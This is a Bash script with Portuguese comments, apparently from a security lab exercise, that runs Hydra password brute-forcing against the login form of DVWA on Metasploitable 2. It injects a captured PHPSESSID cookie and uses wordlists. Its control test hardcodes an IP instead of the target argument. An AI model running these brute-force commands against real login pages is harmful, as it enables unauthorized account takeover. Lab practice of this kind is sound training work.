#!/bin/bash
# ============================================================
# Automação de tentativas no formulário web (DVWA - Brute Force, security=low)
# Alvo: DVWA rodando no Metasploitable 2
# Ferramenta: Hydra (o Medusa com módulo "http" genérico não
#             interpreta corretamente a sintaxe deste formulário
#             nesta versão - ver README para detalhes do diagnóstico)
# ============================================================
# Uso: ./02_dvwa_bruteforce.sh <IP_DO_DVWA> "<PHPSESSID>"
#
# Antes de rodar:
# 1. Acesse http://<IP_DO_DVWA>/dvwa/login.php e faça login (admin/password)
# 2. Vá em DVWA Security > selecione "Low" > Submit
# 3. Vá até a página "Brute Force" para manter a sessão ativa nela
# 4. Abra o F12 > Storage/Application > Cookies e copie o valor de PHPSESSID

ALVO="$1"
SESSID="$2"

if [ -z "$ALVO" ] || [ -z "$SESSID" ]; then
  echo "Uso: $0 <IP_DO_DVWA> <PHPSESSID>"
  exit 1
fi

echo "[*] IMPORTANTE: o formulário de Brute Force do DVWA usa método GET."
echo "    Por isso o módulo correto é http-get-form (NÃO http-post-form)."
echo ""
echo "[*] Teste de controle (deve FALHAR) com senha propositalmente errada:"
hydra -l admin -p senhaerrada999 192.168.56.101 http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie\: PHPSESSID=${SESSID}; security=low:F=Username and/or password incorrect"

echo ""
echo "[*] Iniciando ataque de força bruta via Hydra (formulário web DVWA)..."
hydra -L ../wordlists/usuarios.txt -P ../wordlists/senhas.txt -V "$ALVO" http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie\: PHPSESSID=${SESSID}; security=low:F=Username and/or password incorrect"

# Observações importantes:
# - F=  é o texto que aparece na tela quando o login falha (DENY-SIGNAL).
# - H=Cookie\:  injeta o cookie de sessão e o nível de segurança; o
#   backslash antes do ":" é obrigatório para não confundir o parser do Hydra.
# - Resultado esperado: 1 credencial válida (admin:password), não todas.
#   Se TODAS as combinações aparecerem como sucesso, é sinal de falso
#   positivo (cookie expirado, ou módulo/método HTTP errado) -- refaça
#   a captura do PHPSESSID e confira o método do formulário (GET/POST)
#   inspecionando o HTML com -d (debug).
